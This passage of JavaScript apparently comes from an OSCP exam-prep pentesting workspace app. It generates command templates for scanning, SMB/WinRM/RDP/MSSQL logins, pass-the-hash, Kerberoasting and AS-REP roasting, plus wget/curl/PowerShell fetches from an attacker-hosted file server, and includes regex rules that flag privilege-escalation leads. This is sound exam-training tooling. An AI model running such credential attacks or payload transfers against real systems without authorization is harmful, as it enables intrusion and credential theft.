 root.innerHTML=t.ports?.length?`<table class="serviceTable"><thead><tr><th>Port</th><th>Service</th></tr></thead><tbody>${t.ports.map(p=>`<tr><td>${esc(p.port)}/${esc(p.proto)}</td><td>${esc((p.service||'')+(p.product?' · '+p.product:'')+(p.version?' '+p.version:''))}</td></tr>`).join('')}</tbody></table>`:'No imported service data.';
}

/* Patch workspace rendering with resume/timeline/service data. */
const v8RenderWorkspaceBase=renderWorkspace;
renderWorkspace=function(){v8RenderWorkspaceBase();const t=activeTarget();if(!t)return;$('#workspaceResume').innerHTML=resumeHTML(t);const rb=$('#workspaceReturnToBank');if(rb)rb.onclick=()=>{try{window.__oscpBankReturn=false;window.OSCP_PROOF_BANK?.open?.()}catch(_){}};renderTimeline(t);renderServices(t)};

/* Log common events. */
const v8AddFinding=$('#addFinding').onclick;
$('#addFinding').onclick=()=>{const before=activeTarget()?.findings?.length||0;v8AddFinding();const t=activeTarget();if(t&&t.findings.length>before){const f=t.findings.at(-1);logEvent(t,'finding',`Finding added: ${f.title}`);saveTargets();renderTimeline(t)}};
const v8AddPath=$('#addPath').onclick;
$('#addPath').onclick=()=>{const before=activeTarget()?.path?.length||0;v8AddPath();const t=activeTarget();if(t&&t.path.length>before){const p=t.path.at(-1);logEvent(t,p.type,`Attack path: ${p.label}`);saveTargets();renderTimeline(t)}};

/* Board */
function clampExamPoints(v){return window.OSCP_UTILS.clampExamPoints(v)}

/* Roast #31: the Move hub card lives in template.html, so the BOF
   reference-only note is added at runtime, once, from core-app.js. */


/* Command Builder */
const V8_CMD_SERVICES=['TRIAGE','NMAP','WEB','SMB','RPCBIND','MSRPC','NFS','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','FILE TRANSFER'];
const V8_CMD_TEMPLATES={
 triage:{title:'Target triage',services:['TRIAGE'],make:(t,c,x)=>{const dst=cmdTarget(t),ports=openPorts(t);return[
  `nmap -n -Pn -sV --top-ports 100 -oA ${safeName(t)}-quick ${dst}`,
  `nmap -n -Pn -p- --min-rate 1000 -oA ${safeName(t)}-tcp ${dst} &`,
  ...(ports?[`nmap -n -Pn -sC -sV -p ${ports} -oA ${safeName(t)}-services ${dst}`]:['# Enumerate quick-scan services while the full scan runs; import/record open ports to add the focused service scan automatically.'])
 ]}},
 nmap:{title:'Focused Nmap',services:['NMAP'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `nmap -n -Pn -sC -sV -p ${openPorts(t)||'<OPEN_PORTS>'} -oA ${name}-services ${dst}`,
  `sudo nmap -n -Pn -sU --top-ports 50 -oA ${name}-udp-top50 ${dst}`
 ]}},
 web:{title:'Web enumeration',services:['WEB'],make:(t,c,x)=>{const override=String(x||'').trim().replace(/^https?:\/\//i,'').replace(/\/.*$/,'').replace(/:\d+$/,''),base=override?{...t,host:override}:t,urls=webSurfaceUrls(base,false),ipUrls=webSurfaceUrls(t,true),domain=override||settings.DOMAIN||'domain.local',lines=[];urls.forEach((url,i)=>{let resolved='';if(override&&t?.ip){try{const u=new URL(url),port=u.port||((u.protocol==='https:')?'443':'80');resolved=`curl -ki --resolve ${shQuote(`${u.hostname}:${port}:${t.ip}`)} ${shQuote(url)}`}catch(_){}}lines.push(`whatweb ${shQuote(url)}`,resolved||`curl -ki ${shQuote(url)}`,`feroxbuster -u ${shQuote(url)} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt`);const ipUrl=ipUrls[i]||url;lines.push(`ffuf -u ${shQuote(ipUrl)} -H ${shQuote('Host: FUZZ.'+domain)} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt`)});return lines}},

 smb:{title:'SMB validation',services:['SMB'],make:(t,c,x)=>credCommands(t,c,'SMB',[
  `nxc smb {TARGET} -u {U} -p {P}`,
  `nxc smb {TARGET} -u {U} -p {P} --shares`,
  `smbclient -L {SMB_TARGET} -U {UP}`
 ])},
 rpcbind:{title:'RPCbind enumeration',services:['RPCBIND'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `rpcinfo -p ${dst}`,
  `nmap -n -Pn -p 111 --script rpcinfo -oA ${name}-rpcbind ${dst}`
 ]}},
 msrpc:{title:'MSRPC endpoint mapper',services:['MSRPC'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `impacket-rpcdump ${dst}`,
  `nmap -n -Pn -p 135 --script msrpc-enum -oA ${name}-msrpc ${dst}`
 ]}},
 nfs:{title:'NFS enumeration',services:['NFS'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `showmount -e ${dst}`,
  `nmap -n -Pn -p 2049 --script nfs-showmount,nfs-ls,nfs-statfs -oA ${name}-nfs ${dst}`
 ]}},
 winrm:{title:'WinRM validation',services:['WINRM'],make:(t,c,x)=>credCommands(t,c,'WINRM',[
  `nxc winrm {TARGET} -u {U} -p {P}`,
  `evil-winrm -i {TARGET} -u {U} -p {P}`
 ])},
 rdp:{title:'RDP validation',services:['RDP'],make:(t,c,x)=>credCommands(t,c,'RDP',[
  `nxc rdp {TARGET} -u {U} -p {P}`
 ])},
 ssh:{title:'SSH',services:['SSH'],make:(t,c,x)=>credCommands(t,c,'SSH',[
  `ssh {SSH_PORT}{SSH_TARGET}`
 ])},
 mssql:{title:'MSSQL',services:['MSSQL'],make:(t,c,x)=>credCommands(t,c,'MSSQL',[
  `nxc mssql {TARGET} -u {U} -p {P}`,
  `impacket-mssqlclient {MSSQL_TARGET} -windows-auth`
 ])},
 ldap:{title:'LDAP',services:['LDAP'],make:(t,c,x)=>{
  const uri=ldapURIForTarget(t),base=normalizeBaseDN(x||settings.DOMAIN);
  const out=[`ldapsearch -x -H ${uri} -s base namingContexts`];
  if(!c)return out;
  const ident=credentialIdentity(c),type=String(c.type||'password').toLowerCase();
  if(ident.scope==='local'){out.push('# Local SAM credential selected: LDAP authenticates domain identities. Use a local-auth protocol path instead.');return out}
  if(ident.scope==='application'){out.push('# Application-scoped credential selected: do not reinterpret it as an LDAP/domain password.');return out}
  if(type==='ntlm'){out.push('# NTLM hash selected: simple ldapsearch cannot use pass-the-hash. Use a hash-capable AD client for the exact LDAP task or obtain a Kerberos ticket first.');return out}
  if(type!=='password'){out.push(`# ${type} material selected: use the Credential Material Router for the correct LDAP authentication path.`);return out}
  const dom=ident.domain||settings.DOMAIN||'',bind=/\\|@/.test(ident.raw)?ident.raw:(dom?ident.user+'@'+dom:ident.user);
  out.push(`ldapsearch -x -H ${uri} -D ${shQuote(bind)} -W -b ${shQuote(base)} '(objectClass=user)' sAMAccountName`);
  return out;
 }},
 kerberos:{title:'Kerberos',services:['KERBEROS'],make:(t,c,x)=>{
  const rawDc=String(settings.DC_IP||t?.ip||'').trim(),dc=rawDc?shQuote(rawDc):'$DC_IP';
  if(!c){const domain=settings.DOMAIN||'DOMAIN';return [`impacket-GetNPUsers ${shQuote(domain+'/')} -dc-ip ${dc} -usersfile users.txt -no-pass`]}
  const ident=credentialIdentity(c),domain=ident.domain||settings.DOMAIN||'DOMAIN',type=String(c.type||'password').toLowerCase(),user=ident.user,secret=getCredSecret(c);
  if(ident.scope==='local')return ['# Local SAM credential selected: Kerberos authenticates domain principals. Use a local-auth protocol path instead.'];
  if(ident.scope==='application')return ['# Application-scoped credential selected: do not reinterpret it as a Kerberos/domain password.'];
  if(type==='ntlm')return [`impacket-GetUserSPNs ${shQuote(domain+'/'+user)} -hashes :${shQuote(secret)} -dc-ip ${dc} -request`,`impacket-getTGT ${shQuote(domain+'/'+user)} -hashes :${shQuote(secret)} -dc-ip ${dc}`];
  if(type!=='password')return [`# ${type} material selected: use the Credential Material Router for the correct Kerberos proof path.`];
  return [`impacket-GetUserSPNs ${shQuote(domain+'/'+user)} -dc-ip ${dc} -request # password prompts interactively; avoids parser breakage on @/:`,`impacket-GetNPUsers ${shQuote(domain+'/')} -dc-ip ${dc} -usersfile users.txt -no-pass`];
 }},
 transfer:{title:'File transfer helpers',services:['FILE TRANSFER'],make:(t,c,x)=>{const lh=settings.LHOST?String(settings.LHOST):'$LHOST',base='http://'+lh+':8000/file';return[
  `python3 -m http.server 8000 --bind 0.0.0.0`,
  `wget ${shQuote(base)} -O /tmp/file`,
  `curl ${shQuote(base)} -o /tmp/file`,
  `powershell -c ${shQuote('iwr '+base+' -OutFile C:\\Windows\\Temp\\file')}`
 ]}}
};
function safeName(t){return (t.host||t.ip||'target').replace(/[^a-z0-9_-]+/gi,'_')}
function openPorts(t){return (t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed').map(p=>p.port).join(',')}
function servicePortNumbers(t,svc){return[...new Set((t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)===svc).map(p=>+p.port).filter(Boolean))].sort((a,b)=>a-b)}
function servicePortRecord(t,svc,preferred=[]){const rows=(t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)===svc);for(const port of preferred){const hit=rows.find(p=>+p.port===+port);if(hit)return hit}return rows[0]||null}
function serviceTLSHint(p){if(!p)return false;const text=`${p.service||''} ${p.product||''} ${p.version||''} ${p.extra||''}`.toLowerCase();return +p.port===5986||+p.port===443||+p.port===8443||/https|ssl|tls/.test(text)}
function ldapURIForTarget(t){const host=String(t?.ip||settings.DC_IP||'').trim();if(!host)return'$LDAP_URI';const p=servicePortRecord(t,'LDAP',[389,636,3268,3269]),port=+p?.port||389,tls=port===636||port===3269||serviceTLSHint(p),scheme=tls?'ldaps':'ldap',defaultPort=(scheme==='ldap'?389:636),suffix=port===defaultPort?'':`:${port}`;return shQuote(`${scheme}://${host}${suffix}`)}
function webSurfaceUrls(t,useIp=false){
 const host=String(useIp?(t?.ip||''):(t?.host||t?.ip||'')).trim()||'$TARGET',ports=(t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)==='WEB');
 if(!ports.length)return[`http://${host}/`];
 const seen=new Set(),out=[];for(const p of ports){const text=`${p.service||''} ${p.product||''} ${p.extra||''}`.toLowerCase(),port=+p.port,https=port===443||port===8443||/https|ssl/.test(text),scheme=https?'https':'http',suffix=(scheme==='http'&&port===80)||(scheme==='https'&&port===443)?'':`:${port}`,url=`${scheme}://${host}${suffix}/`;if(!seen.has(url)){seen.add(url);out.push(url)}}return out.slice(0,6)
}
function getCredSecret(c){return sessionCredentialSecrets[c.id]||c.secret||'PASSWORD'}
// Normalize the identity once. The credential UI accepts user, DOMAIN\\user or user@domain;
// command generation must not accidentally turn a qualified identity into domain/DOMAIN\\user.
function credentialIdentity(c){const raw=String(c?.user||'').trim();let user=raw||'USER',domain=String(settings.DOMAIN||'').trim();if(raw.includes('\\')){const i=raw.indexOf('\\'),d=raw.slice(0,i).trim(),u=raw.slice(i+1).trim();if(d)domain=d;if(u)user=u}else if(raw.includes('@')){const i=raw.lastIndexOf('@'),u=raw.slice(0,i).trim(),d=raw.slice(i+1).trim();if(u)user=u;if(d)domain=d}return{raw,user:user||'USER',domain,scope:String(c?.scope||'domain').toLowerCase()}}
// POSIX-shell quote dynamic values before placing them in copyable commands. This
// prevents spaces, $, !, quotes, semicolons and other credential characters from
// changing the command the user intended to run.
function shQuote(v){const s=String(v??'');return "'"+s.replaceAll("'","'\"'\"'")+"'"}
function cmdTarget(t,fallback='$TARGET'){const v=String(t?.ip||'').trim();return v?shQuote(v):fallback}
function credCommands(t,c,svc,lines){
 if(!c)return [`# Select a credential for ${svc}`];
 const ident=credentialIdentity(c),user=ident.user,domain=ident.domain||'DOMAIN',scope=ident.scope,secret=getCredSecret(c),type=String(c.type||'password').toLowerCase(),rawTarget=String(t?.ip||'').trim(),target=rawTarget?shQuote(rawTarget):'$TARGET';
 if(scope==='application')return [`# Application-scoped credential selected: do not fan it into ${svc} as an OS/domain password. Use it only with the application/protocol that issued it, unless you separately validate credential reuse.`];
 const u=shQuote(user),p=shQuote(secret),domainArg=(scope==='domain'&&ident.domain)?` -d ${shQuote(ident.domain)}`:'',localArg=scope==='local'?' --local-auth':'',nxcScope=localArg||domainArg;
 const smbUser=scope==='domain'&&ident.domain?ident.domain+'\\'+user:user,up=shQuote(smbUser+'%'+secret),mssql=rawTarget?shQuote((scope==='domain'&&ident.domain?ident.domain+'/':'')+user+':'+secret+'@'+rawTarget):'$MSSQL_TARGET',sshTarget=rawTarget?shQuote(user+'@'+rawTarget):'$SSH_TARGET',sshPort=servicePortNumbers(t,'SSH')[0]||22,sshPortArg=sshPort!==22?` -p ${sshPort}`:'',smbTarget=rawTarget?shQuote('//'+rawTarget):'//$TARGET';
 const winrmRec=servicePortRecord(t,'WINRM',[5985,5986]),winrmPort=+winrmRec?.port||5985,winrmTLS=serviceTLSHint(winrmRec),winrmCustom=!!winrmRec&&(!(servicePortNumbers(t,'WINRM').includes(5985)&&servicePortNumbers(t,'WINRM').includes(5986))),winrmNxc=winrmCustom?` --port ${winrmPort} --check-proto ${winrmTLS?'https':'http'}`:'',winrmEvil=`${winrmTLS?' -S':''}${winrmPort!==5985?` -P ${winrmPort}`:''}`;
 const rdpPort=servicePortNumbers(t,'RDP')[0]||3389,rdpNxc=rdpPort!==3389?` --port ${rdpPort}`:'';
 const mssqlPort=servicePortNumbers(t,'MSSQL')[0]||1433,mssqlNxc=mssqlPort!==1433?` --port ${mssqlPort}`:'',mssqlImp=mssqlPort!==1433?` -port ${mssqlPort}`:'';
 // Route NT hashes to pass-the-hash flags instead of silently treating them as passwords.
 // Unsupported material types are stopped here so the builder cannot emit a plausible-but-wrong command.
 if(type==='ntlm'){
  const h=shQuote(secret),impacketTarget=rawTarget?shQuote((scope==='domain'&&ident.domain?ident.domain+'/':'')+user+'@'+rawTarget):'$IMPACKET_TARGET';
  if(svc==='SMB')return [`nxc smb ${target} -u ${u} -H ${h}${nxcScope}`,`nxc smb ${target} -u ${u} -H ${h} --shares${nxcScope}`,`smbclient -L ${smbTarget} -U ${shQuote(smbUser+'%'+secret)} --pw-nt-hash`];
  if(svc==='WINRM')return [`nxc winrm ${target}${winrmNxc} -u ${u} -H ${h}${nxcScope}`,`evil-winrm -i ${target} -u ${u} -H ${h}${winrmEvil}`];
  if(svc==='RDP')return [`nxc rdp ${target}${rdpNxc} -u ${u} -H ${h}${nxcScope}`];
  if(svc==='MSSQL'){const out=[`nxc mssql ${target}${mssqlNxc} -u ${u} -H ${h}${nxcScope}`];if(scope==='domain')out.push(`impacket-mssqlclient${mssqlImp} ${impacketTarget} -hashes :${h} -windows-auth`);else out.push('# Local MSSQL Windows auth: validate with NetExec --local-auth above; qualify HOSTNAME/user explicitly before using another client.');return out}
  if(svc==='LDAP')return [scope==='local'?'# Local SAM credential selected: LDAP/Kerberos are domain services. Validate this credential on local protocols instead.':'# NTLM hash selected: simple ldapsearch -w cannot use pass-the-hash. Use a hash-capable AD client for the exact LDAP task, or obtain a Kerberos ticket first.'];
  return [`# ${svc}: NTLM hash selected. Confirm this client/protocol supports pass-the-hash before use.`];
 }
 // Never reinterpret bearer tokens, tickets, certificates or keys as passwords.
 // A plausible-looking command with the wrong credential material wastes more exam time than no command.
 if(type==='ssh key'){
  if(svc==='SSH')return [`# SSH key selected: use the Credential Material Router and the actual key FILE path, e.g. ssh -i /path/to/key${sshPortArg} ${sshTarget}. The saved secret/note is never inserted as a path.`];
  return [`# SSH key selected: ${svc} does not consume an SSH private key. Use the Credential Material Router.`];
 }
 if(type==='ccache')return [`# ccache selected: export KRB5CCNAME to the actual ticket-cache FILE and use a Kerberos-capable client (-k / -no-pass as appropriate). Use the Credential Material Router.`];
 if(type==='certificate')return [`# certificate selected: use the Credential Material Router for certificate authentication / ticket acquisition; do not pass certificate material to a password flag.`];
 if(type==='token')return [`# token selected: bearer/application tokens are not generic OS passwords. Use the token only with the application/protocol that issued it; see the Credential Material Router.`];
 if(type!=='password')return [`# ${type} material selected: this ${svc} template expects password or supported NTLM material. Use the Credential Material Router.`];
 if(scope==='local'&&(svc==='LDAP'||svc==='KERBEROS'))return [`# Local SAM credential selected: ${svc} is a domain-authentication path. Use SMB/WinRM/RDP/MSSQL/SSH as appropriate, or change scope only after proving the identity is also a domain account.`];
 if(svc==='WINRM')return [`nxc winrm ${target}${winrmNxc} -u ${u} -p ${p}${nxcScope}`,`evil-winrm -i ${target} -u ${u} -p ${p}${winrmEvil}`];
 if(svc==='RDP')return [`nxc rdp ${target}${rdpNxc} -u ${u} -p ${p}${nxcScope}`];
 if(svc==='MSSQL'){const out=[`nxc mssql ${target}${mssqlNxc} -u ${u} -p ${p}${nxcScope}`];if(scope==='domain'&&rawTarget)out.push(`impacket-mssqlclient${mssqlImp} ${shQuote((ident.domain?ident.domain+'/':'')+user+'@'+rawTarget)} -windows-auth # password prompts interactively`);else if(scope==='local')out.push('# Local MSSQL Windows auth: validate with NetExec --local-auth above; qualify HOSTNAME/user explicitly before another client.');else out.push('# Set a concrete MSSQL target before using the Impacket client.');return out}
 return lines.map(x=>x.replaceAll('{MSSQL_TARGET}',mssql).replaceAll('{SSH_PORT}',sshPort!==22?`-p ${sshPort} `:'').replaceAll('{SSH_TARGET}',sshTarget).replaceAll('{SMB_TARGET}',smbTarget).replaceAll('{TARGET}',target).replaceAll('{UP}',up).replaceAll('{U}',u).replaceAll('{P}',p)).map(x=>/^nxc\s/i.test(x)?x+nxcScope:x);
}
function domainDN(d){return d?d.split('.').filter(Boolean).map(x=>'DC='+x).join(','):'DC=domain,DC=local'}
function normalizeBaseDN(v){const s=String(v||'').trim();if(!s)return domainDN(settings.DOMAIN);return /(?:^|,)\s*(?:DC|OU|CN)=/i.test(s)?s:domainDN(s.replace(/^@/,''))}
function templateMatches(k,svc){return V8_CMD_TEMPLATES[k].services.includes(svc)}
async function copyBuiltCommandsSafely(){
 const text=$('#builtCommands').textContent||'';
 const result=lintCommand(text);
 const blockers=result.issues.filter(i=>i.sev==='block');
 if(blockers.length){
  const names=blockers.map(i=>i.title).join(' · ');
  const inline=$('#cmdGuardInline');if(inline)inline.innerHTML=guardIssuesHTML(result);
  toast(`Copy blocked — fix ${blockers.length} guard issue${blockers.length===1?'':'s'} first: ${names}`);
  return;
 }
 const warnings=result.issues.filter(i=>i.sev==='warn');
 if(warnings.length){
  const ok=confirm('Guard warning(s):\n\n'+warnings.map(i=>'• '+i.title+': '+i.why).join('\n')+'\n\nCopy these commands anyway?');
  if(!ok){toast('Copy cancelled — review guard warnings');return;}
 }
 const _ok=await copyText(text);setCopyStatus($('#copyBuiltCommands'),_ok,'Guard checked — commands copied','Copy blocked by browser');toast(_ok?'Guard checked — commands copied':'Copy blocked by browser');
}

/* Cockpit/workspace timeline integration. */

/* Patch status changes into timeline. */
['wsRole','wsStage','wsConfidence'].forEach(id=>{
 const el=$('#'+id),old=el.onchange;
 el.onchange=()=>{const t=activeTarget(),before=t?{role:t.role,stage:t.stage,confidence:t.confidence}:null;old&&old();const after=activeTarget();if(after&&before){const val=id==='wsRole'?after.role:id==='wsStage'?after.stage:after.confidence;const prev=id==='wsRole'?before.role:id==='wsStage'?before.stage:before.confidence;if(val!==prev){logEvent(after,'state',`${id.replace('ws','')}: ${prev} → ${val}`);saveTargets();renderTimeline(after)}}};
});

/* Exam board shortcut */
function renderAllV8(){renderAllV7();renderScanPreview();}
const v8Switch=switchView;
switchView=function(id){v8Switch(id);if(id==='intakeView')renderScanPreview();};

/* ===== V9 Output Analyzer / Evidence list / Recovery ===== */
window.__OSCP_CORE_STAGE__='v9';
let evidenceVault=safeStoredArray(STORE+'evidenceVault');
let analyzerDetections=[];
let autosnapshots=safeStoredArray(STORE+'autosnapshots');
let v9Dirty=false;
let lastSnapshotAt=+(safeStoreGet(STORE+'lastSnapshotAt','0')||0);

const OUTPUT_RULES=[
 {id:'seimp',level:'high',title:'SeImpersonatePrivilege is enabled',tag:'[WIN:SEIMPERSONATE]',signal:'seimp',confidence:'high',re:/SeImpersonatePrivilege[^\r\n]*Enabled/i,why:'Strong Windows token-impersonation lead. Validate exact build, service context and compatible primitive before choosing a technique.'},
 {id:'seassign',level:'high',title:'SeAssignPrimaryTokenPrivilege is enabled',tag:'[WIN:SEIMPERSONATE]',signal:'seimp',confidence:'high',re:/SeAssignPrimaryTokenPrivilege[^\r\n]*Enabled/i,why:'Token-creation/assignment privilege is present; validate the exact compatible path.'},
 {id:'sebackup',level:'high',title:'SeBackupPrivilege is enabled',tag:'[WIN:BACKUP]',signal:null,confidence:'high',re:/SeBackupPrivilege[^\r\n]*Enabled/i,why:'Protected-file read may be possible. Presence is not the same as SYSTEM; validate the file-read path.'},
 {id:'serestore',level:'warn',title:'SeRestorePrivilege is enabled',tag:'[WIN:PRIV]',signal:null,confidence:'prereq',re:/SeRestorePrivilege[^\r\n]*Enabled/i,why:'A sensitive Windows privilege is enabled. Validate exact write/restore semantics before pursuing.'},
 {id:'sedebug',level:'warn',title:'SeDebugPrivilege is enabled',tag:'[WIN:PRIV]',signal:null,confidence:'prereq',re:/SeDebugPrivilege[^\r\n]*Enabled/i,why:'Debug access can be powerful but context and accessible privileged processes still matter.'},
 {id:'system',level:'high',title:'SYSTEM shell explicitly confirmed',tag:'[EVIDENCE:PACKET]',signal:null,confidence:'exploited',re:/NT AUTHORITY\\SYSTEM/i,why:'The pasted output explicitly contains NT AUTHORITY\\SYSTEM. Transition to proof/evidence rather than continuing random privesc.' ,status:'privesc'},
 {id:'root',level:'high',title:'root identity explicitly confirmed',tag:'[EVIDENCE:PACKET]',signal:null,confidence:'exploited',re:/uid=0\(root\)/i,why:'The pasted id output confirms effective root identity. Transition to proof/evidence.',status:'privesc'},
 {id:'sudo-nopass',level:'high',title:'sudo NOPASSWD entry detected',tag:'[LINUX:SUDO]',signal:'sudo',confidence:'high',re:/NOPASSWD\s*:/i,why:'A sudo rule may provide a direct high-signal path. Validate exact binary, allowed args, environment and controllable dependencies.'},
 {id:'sudo-setenv',level:'warn',title:'sudo SETENV detected',tag:'[LINUX:SUDO]',signal:'sudo',confidence:'prereq',re:/\bSETENV\b/i,why:'Environment preservation/control may matter for an allowed sudo command. Validate what variables actually reach privileged execution.'},
 {id:'cap-setuid',level:'high',title:'cap_setuid capability detected',tag:'[LINUX:CAPABILITIES]',signal:null,confidence:'high',re:/cap_setuid/i,why:'A file capability may permit UID manipulation depending on the exact binary and effective/permitted capability flags.'},
 {id:'cap-dac',level:'warn',title:'DAC-bypass capability detected',tag:'[LINUX:CAPABILITIES]',signal:null,confidence:'prereq',re:/cap_dac_(?:read_search|override)/i,why:'Potential protected-file access. Validate exact binary semantics before treating it as privesc.'},
 {id:'docker-group',level:'warn',title:'docker group membership detected',tag:'[LINUX:CONTAINER]',signal:'container',confidence:'prereq',re:/(?:groups=.*\bdocker\b|\bdocker\b.*\bgroup\b|\bGroups\b[^\r\n]*\bdocker\b)/i,why:'Container tooling alone is not enough; validate socket access, host mounts or other host-resource control.'},
 {id:'lxd-group',level:'warn',title:'lxd/lxc group membership detected',tag:'[LINUX:CONTAINER]',signal:'container',confidence:'prereq',re:/(?:groups=.*\b(?:lxd|lxc)\b|\bGroups\b[^\r\n]*\b(?:lxd|lxc)\b)/i,why:'Validate actual container management permissions and host-resource exposure.'},
 {id:'pwned',level:'high',title:'Administrative-capable NetExec result detected',tag:'[AD:LATERAL]',signal:'creds',confidence:'high',re:/Pwn3d!/i,why:'The output reports administrative-capable access. Record the credential context and validate the intended remote-execution/lateral path.'},
 {id:'nxc-valid',level:'warn',title:'Successful authentication-like NetExec output detected',tag:'[CREDS:FANOUT]',signal:'creds',confidence:'prereq',re:/\[\+\][^\r\n]*(?:SMB|WINRM|RDP|MSSQL|LDAP)[^\r\n]*(?::|\s)(?!.*Pwn3d)/i,why:'Authentication appears successful. Authorization/admin capability must be assessed separately.'},
 {id:'krb-skew',level:'err',title:'Kerberos clock-skew error detected',tag:'[ERROR:KRB_SKEW]',signal:null,confidence:'unconfirmed',re:/KRB_AP_ERR_SKEW|clock skew/i,why:'Fix DC/DNS/time alignment before debugging the attack technique itself.'},
 {id:'kdc-preauth',level:'err',title:'Kerberos pre-authentication failure detected',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_PREAUTH_FAILED/i,why:'Check exact principal/domain and authentication material before changing attack paths.'},
 {id:'no-kdc',level:'err',title:'Cannot contact KDC detected',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/Cannot contact any KDC|cannot find KDC/i,why:'Validate DNS, DC hostname, routing and port 88 first.'},
 {id:'krb-preauth-required',level:'warn',title:'Kerberos PREAUTH_REQUIRED detected — identity signal, not roastability',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_PREAUTH_REQUIRED/i,why:'The KDC is requesting normal pre-authentication and commonly confirms the principal exists. Do not label this AS-REP roastable unless hash material is actually returned.'},
 {id:'krb-spn-unknown',level:'warn',title:'Kerberos service principal / target name error detected',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_S_PRINCIPAL_UNKNOWN|server not found in kerberos database/i,why:'Verify the service SPN, FQDN, DNS mapping and actual target host before changing a known credential.'},
 {id:'krb-modified',level:'warn',title:'Kerberos ticket/service identity mismatch detected',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KRB_AP_ERR_MODIFIED|message stream modified/i,why:'Check target FQDN/SPN, DNS, stale ticket context and duplicate service identity before changing the credential.'},
 {id:'rubeus-asrep-material',level:'high',title:'AS-REP roast hash material returned',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/\$krb5asrep\$(?:17|18|23)\$/i,why:'Actual AS-REP hash material is present. Save it exactly, crack offline only if justified, and do not confuse this with PREAUTH_REQUIRED.'},
 {id:'rubeus-tgs-material',level:'high',title:'Kerberoast TGS hash material returned',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/\$krb5tgs\$(?:17|18|23)\$/i,why:'Actual service-ticket hash material is present. Record the service account/SPN and crack offline only if worthwhile.'},
 {id:'rubeus-ptt-success',level:'high',title:'Rubeus ticket import success detected',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/Ticket successfully imported|successfully imported (?:the )?ticket/i,why:'The ticket was imported into a Windows logon session. Verify with klist, then test only the exact service/FQDN the ticket should authorize.'},
 {id:'smb-logon',level:'err',title:'SMB logon failure detected',tag:'[ERROR:SMB]',signal:null,confidence:'unconfirmed',re:/STATUS_LOGON_FAILURE|NT_STATUS_LOGON_FAILURE/i,why:'Re-check account/domain/secret format. This is an authentication failure, not proof the service is irrelevant.'},
 {id:'smb-denied',level:'warn',title:'SMB access denied detected',tag:'[ERROR:SMB]',signal:null,confidence:'unconfirmed',re:/STATUS_ACCESS_DENIED|NT_STATUS_ACCESS_DENIED/i,why:'Authentication may have worked while authorization failed. Separate the two questions.'},
 {id:'http403',level:'warn',title:'HTTP 403 detected',tag:'[ERROR:403]',signal:'web',confidence:'unconfirmed',re:/HTTP\/(?:1\.[01]|2)\s+403|403 Forbidden/i,why:'The resource may exist. Validate vhost, auth context, method, path normalization and backend differences rather than assuming dead content.'},
 {id:'alwaysinstall',level:'high',title:'AlwaysInstallElevated indicators detected',tag:'[WIN:REGISTRY]',signal:null,confidence:'prereq',test:t=>(t.match(/AlwaysInstallElevated/gi)||[]).length>=2&&((t.match(/0x1/gi)||[]).length>=2),why:'Both policy locations appear in the pasted output. Verify both are actually set to 1 on the current target before treating it as a path.'},
 {id:'nmap',level:'warn',title:'Nmap output detected — use Scan Intake',tag:'[SERVICE:UNKNOWN]',signal:null,confidence:'unconfirmed',re:/Nmap scan report for|<nmaprun\b|Ports:\s+\d+\/open\//i,why:'The app can parse Nmap structurally in Scan Intake. Import it there rather than converting it into a generic finding.',skipApply:true}
];

function excerptFor(text,rule){
 const re=rule.re;if(!re)return text.slice(0,180);
 const m=text.match(re);if(!m)return text.slice(0,180);
 const i=Math.max(0,(m.index||0)-90),j=Math.min(text.length,(m.index||0)+m[0].length+120);
 return text.slice(i,j).replace(/\r/g,'').trim();
}
function analyzeText(text){
 const found=[];
 for(const r of OUTPUT_RULES){
  const hit=r.test?r.test(text):(r.re&&r.re.test(text));
  if(hit)found.push({...r,excerpt:excerptFor(text,r),selected:!r.skipApply});
 }
 return found;
}
function renderAnalyzer(){
 const root=$('#analyzerResults'),stats=$('#analyzerStats');if(!root)return;
 stats.textContent=analyzerDetections.length?`${analyzerDetections.length} deterministic pattern(s) detected`:'No detections.';
 $('#applyAllDetections').disabled=!analyzerDetections.some(x=>x.selected&&!x.skipApply);
 root.innerHTML=analyzerDetections.length?analyzerDetections.map((d,i)=>`<div class="detectCard ${d.level}"><div class="row" style="justify-content:space-between"><div><label><input class="detectSelect" data-di="${i}" type="checkbox" ${d.selected&&!d.skipApply?'checked':''} ${d.skipApply?'disabled':''}> <span class="detectTitle">${esc(d.title)}</span></label><div class="chips" style="margin-top:5px"><span class="chip">${esc(d.tag)}</span>${d.signal?`<span class="chip">signal:${esc(d.signal)}</span>`:''}<span class="chip">${esc(confLabel(d.confidence))}</span></div></div><button class="btn analyzerOpenTag" data-tag="${esc(d.tag)}">Open tag</button></div><div class="detectReason">${esc(d.why)}</div><div class="detectExcerpt">${esc(d.excerpt)}</div></div>`).join(''):'<div class="muted">No known high-signal pattern detected. That does not mean the output is unimportant; use the full reference/search manually.</div>';
 $$('.detectSelect').forEach(x=>x.onchange=()=>{analyzerDetections[+x.dataset.di].selected=x.checked;renderAnalyzer()});
 $$('.analyzerOpenTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
function renderAnalyzerTarget(){
